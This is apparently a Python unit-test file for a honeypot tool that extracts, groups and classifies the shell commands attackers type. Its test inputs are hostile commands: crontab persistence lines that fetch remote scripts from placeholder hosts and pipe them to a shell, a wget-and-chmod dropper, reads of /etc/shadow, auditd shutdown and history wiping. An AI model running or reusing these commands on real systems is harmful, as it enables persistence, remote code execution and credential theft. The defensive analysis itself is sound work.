"""Phase 5.4: candidate-command extraction (tools/extract_commands.py)."""

import os
import sys
import unittest

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, os.path.join(ROOT, "tools"))

import extract_commands as ec  # noqa: E402


class CleanTests(unittest.TestCase):
    def test_capture_escapes_removed(self):
        self.assertEqual(ec.clean(r"awk -F: \'{print \$1}\' /etc/passwd"),
                         "awk -F: '{print $1}' /etc/passwd")
        self.assertEqual(ec.clean(r"du -sh /\*"), "du -sh /*")
        self.assertEqual(ec.clean(r"sed -i '/\^root/d' /etc/passwd"), "sed -i '/^root/d' /etc/passwd")

    def test_real_escapes_kept(self):
        line = r"find / -name x -exec cat {} \;"
        self.assertEqual(ec.clean(line), line)


class FamilyTests(unittest.TestCase):
    def test_family(self):
        self.assertEqual(ec.family("cat /etc/shadow"), "cat:/etc/shadow")
        self.assertEqual(ec.family("sudo systemctl stop auditd"), "systemctl:stop")
        self.assertEqual(ec.family("/bin/uname -a"), "uname")
        self.assertEqual(ec.family("cd /tmp && wget http://x.example/a.sh && chmod +x a.sh"),
                         "cd+wget+chmod")
        # quoted ; and | are not split; URLs, redirections and $(...) are not details (2026-11-11)
        a = "(crontab -l 2>/dev/null; echo '*/5 * * * * curl -fsSL http://a.example/s.sh | sh') | crontab -"
        b = '(crontab -l; echo "* * * * * wget -qO- http://198.51.100.9/x | bash") | crontab -'
        self.assertEqual(ec.family(a), "crontab+echo")
        self.assertEqual(ec.family(b), "crontab+echo")
        self.assertEqual(ec.family('python3 -c "import os; os.setuid(0)"'), "python3")
        self.assertEqual(ec.family("grep -r password /etc 2>/dev/null"), "grep:/etc")
        self.assertEqual(ec.family("kill -9 $(pgrep xmrig)"), "kill:xmrig")
        # 2026-11-16: segments that reduce to a flag or nothing
        self.assertEqual(ec.family("sudo -l"), "sudo")
        self.assertEqual(ec.family("sudo -ln"), "sudo")
        self.assertEqual(ec.family("env --fake"), "env")
        self.assertEqual(ec.family("env"), "env")
        self.assertEqual(ec.family("HISTFILE=/dev/null"), "assign:HISTFILE")
        self.assertEqual(ec.family("D=$(mktemp -d); cd $D; pwd"), "mktemp+cd+pwd")

    def test_stable_ids(self):
        self.assertEqual(ec.command_id("uname  -a"), ec.command_id("uname -a"))
        self.assertRegex(ec.command_id("id"), r"^cmd-[0-9a-f]{10}$")
        self.assertNotEqual(ec.command_id("id"), ec.command_id("id -u"))


class ReplyTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.probe = ec._Probe()

    @classmethod
    def tearDownClass(cls):
        cls.probe.close()

    def reply(self, command):
        return self.probe.classify(command)[0]

    def test_classes(self):
        self.assertEqual(self.reply("uname -a"), "handled")
        self.assertEqual(self.reply("exit"), "handled")
        self.assertEqual(self.reply("nmap -sn 10.0.0.0/24"), "not_installed")
        self.assertEqual(self.reply("useradd -m hacker"), "fixed_error")
        self.assertEqual(self.reply("export HISTFILE=/dev/null"), "correct_empty")
        self.assertEqual(self.reply("unset HISTFILE ; unset HISTSIZE"), "correct_empty")
        self.assertEqual(self.reply("iptables -L 2>/dev/null"), "correct_empty")
        self.assertEqual(self.reply("ltrace -p 1"), "fallback_empty")
        self.assertEqual(self.reply("stty raw -echo; fg"), "fixed_error")
        self.assertEqual(self.reply("ldd /bin/ls"), "handled")         # system_tools (Batch D)
        self.assertEqual(self.reply("loginctl"), "handled")          # 2026-11-11
        self.assertEqual(self.reply("networkctl"), "not_found")
        # handled, but the reply is a known persona gap (PERSONA_ISSUES 13.1, 13.2)
        self.assertEqual(self.reply("du -sh /usr"), "persona_gap")
        self.assertEqual(self.reply("strings /bin/bash"), "persona_gap")
        self.assertEqual(self.reply("du -sh /root"), "handled")

    def test_keep_rule(self):
        self.assertEqual(ec.KEEP, {"handled", "not_installed", "fixed_error", "correct_empty"})


if __name__ == "__main__":
    unittest.main()
